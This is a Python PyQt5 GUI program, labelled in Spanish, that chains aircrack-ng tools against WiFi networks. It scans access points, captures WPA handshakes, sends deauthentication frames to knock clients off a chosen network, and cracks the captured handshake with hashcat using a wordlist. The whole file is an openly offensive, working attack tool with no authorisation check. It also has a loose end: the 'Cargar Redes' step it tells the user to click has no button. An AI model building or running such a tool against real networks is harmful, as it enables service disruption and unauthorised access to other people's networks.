import sys
import subprocess
import os
import re
from PyQt5.QtWidgets import (
    QApplication, QWidget, QVBoxLayout, QPushButton, QTableWidget,
    QTableWidgetItem, QMessageBox, QHBoxLayout, QFileDialog, QLabel
)
from PyQt5.QtCore import QTimer

class WifiSnifferGUI(QWidget):
    def __init__(self):
        super().__init__()
        self.setWindowTitle("🛰 Sniffer WiFi + Deauth + Wireshark + Hashcat")
        self.setGeometry(300, 150, 800, 450)
        self.layout = QVBoxLayout()
        self.setLayout(self.layout)

        self.info_label = QLabel("Interfaz: wlan0mon | Ejecuta como root")
        self.layout.addWidget(self.info_label)

        self.table = QTableWidget()
        self.table.setColumnCount(3)
        self.table.setHorizontalHeaderLabels(["BSSID", "Canal", "SSID"])
        self.layout.addWidget(self.table)

        self.button_layout = QHBoxLayout()
        self.layout.addLayout(self.button_layout)

        self.scan_btn = QPushButton("🔍 Escanear Redes (airodump-ng)")
        self.scan_btn.clicked.connect(self.scan_networks)
        self.button_layout.addWidget(self.scan_btn)

        self.capture_btn = QPushButton("📥 Capturar Handshake")
        self.capture_btn.clicked.connect(self.capture_handshake)
        self.button_layout.addWidget(self.capture_btn)

        self.deauth_btn = QPushButton("💣 Ataque Deauth")
        self.deauth_btn.clicked.connect(self.deauth_attack)
        self.button_layout.addWidget(self.deauth_btn)

        self.wireshark_btn = QPushButton("🔬 Ver en Wireshark (eapol)")
        self.wireshark_btn.clicked.connect(self.abrir_wireshark)
        self.button_layout.addWidget(self.wireshark_btn)

        self.crack_btn = QPushButton("🧠 Romper Handshake (Hashcat)")
        self.crack_btn.clicked.connect(self.run_hashcat)
        self.button_layout.addWidget(self.crack_btn)

        self.networks = []
        self.capture_folder = os.getcwd()

    def scan_networks(self):
        # Guardar salida temporal para analizar redes
        self.dump_file = os.path.join(self.capture_folder, "scan_result")
        cmd = ["xterm", "-hold", "-e", f"airodump-ng --write {self.dump_file} --output-format csv wlan0mon"]
        subprocess.Popen(cmd)
        QMessageBox.information(self, "Escaneo", "Después de unos segundos, haz clic en 'Cargar Redes'.")

    def load_networks_from_csv(self):
        csv_file = self.dump_file + "-01.csv"
        if not os.path.exists(csv_file):
            QMessageBox.warning(self, "Error", "CSV no encontrado. Espera más o vuelve a escanear.")
            return

        self.networks = []
        with open(csv_file, 'r', encoding='utf-8', errors='ignore') as f:
            lines = f.readlines()
            for line in lines:
                if re.match(r"^([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}", line):
                    parts = line.split(',')
                    if len(parts) > 13:
                        bssid = parts[0].strip()
                        channel = parts[3].strip()
                        ssid = parts[13].strip()
                        self.networks.append((bssid, channel, ssid))

        self.table.setRowCount(len(self.networks))
        for i, (bssid, channel, ssid) in enumerate(self.networks):
            self.table.setItem(i, 0, QTableWidgetItem(bssid))
            self.table.setItem(i, 1, QTableWidgetItem(channel))
            self.table.setItem(i, 2, QTableWidgetItem(ssid))

    def get_selected_network(self):
        row = self.table.currentRow()
        if row == -1:
            return None
        bssid = self.table.item(row, 0).text()
        channel = self.table.item(row, 1).text()
        ssid = self.table.item(row, 2).text()
        return bssid, channel, ssid

    def capture_handshake(self):
        selected = self.get_selected_network()
        if not selected:
            QMessageBox.warning(self, "Error", "Selecciona una red.")
            return
        bssid, channel, ssid = selected
        file_prefix = f"handshake_{bssid.replace(':', '')}"
        cmd = ["xterm", "-hold", "-e", f"airodump-ng -c {channel} --bssid {bssid} -w {file_prefix} wlan0mon"]
        subprocess.Popen(cmd)

    def deauth_attack(self):
        selected = self.get_selected_network()
        if not selected:
            QMessageBox.warning(self, "Error", "Selecciona una red.")
            return
        bssid, _, _ = selected
        cmd = ["xterm", "-hold", "-e", f"aireplay-ng --deauth 10 -a {bssid} wlan0mon"]
        subprocess.Popen(cmd)

    def abrir_wireshark(self):
        selected = self.get_selected_network()
        if not selected:
            QMessageBox.warning(self, "Error", "Selecciona una red.")
            return
        bssid, _, _ = selected
        cap_file = f"handshake_{bssid.replace(':', '')}-01.cap"
        if os.path.exists(cap_file):
            subprocess.Popen(["wireshark", "-Y", "eapol", cap_file])
        else:
            QMessageBox.warning(self, "Error", "Archivo de captura no encontrado.")

    def run_hashcat(self):
        selected = self.get_selected_network()
        if not selected:
            QMessageBox.warning(self, "Error", "Selecciona una red.")
            return
        bssid, _, ssid = selected
        cap_file = f"handshake_{bssid.replace(':', '')}-01.cap"
        hccapx_file = f"{bssid.replace(':', '')}.hccapx"

        if not os.path.exists(cap_file):
            QMessageBox.warning(self, "Error", "No se encontró el archivo .cap para esta red.")
            return

        # Convertir a .hccapx
        subprocess.call(["cap2hccapx", cap_file, hccapx_file])

        if not os.path.exists(hccapx_file):
            QMessageBox.warning(self, "Error", "Fallo al convertir a hccapx.")
            return

        dict_file, _ = QFileDialog.getOpenFileName(self, "Selecciona un diccionario", "", "Diccionarios (*.txt)")
        if not dict_file:
            return

        cmd = ["xterm", "-hold", "-e", f"hashcat -m 2500 -a 0 {hccapx_file} {dict_file} --force"]
        subprocess.Popen(cmd)

if __name__ == "__main__":
    app = QApplication(sys.argv)
    window = WifiSnifferGUI()
    window.show()
    sys.exit(app.exec_())
